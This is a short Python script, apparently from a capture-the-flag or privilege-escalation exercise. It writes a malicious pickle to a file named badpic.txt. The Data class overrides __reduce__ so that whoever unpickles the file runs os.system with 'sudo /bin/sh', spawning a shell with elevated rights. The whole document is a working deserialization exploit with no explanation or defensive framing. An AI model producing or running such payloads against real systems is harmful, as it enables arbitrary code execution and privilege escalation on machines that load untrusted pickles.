#!/bin/env python3

import pickle
import os

class Data:
    def __init__(self, data):
        self.data = data

    def __reduce__(self):
        return (os.system, ("echo 'Here the shell'; sudo /bin/sh",))

obj = Data("hello")

with open("badpic.txt", "wb") as f:
    pickle.dump(obj, f)

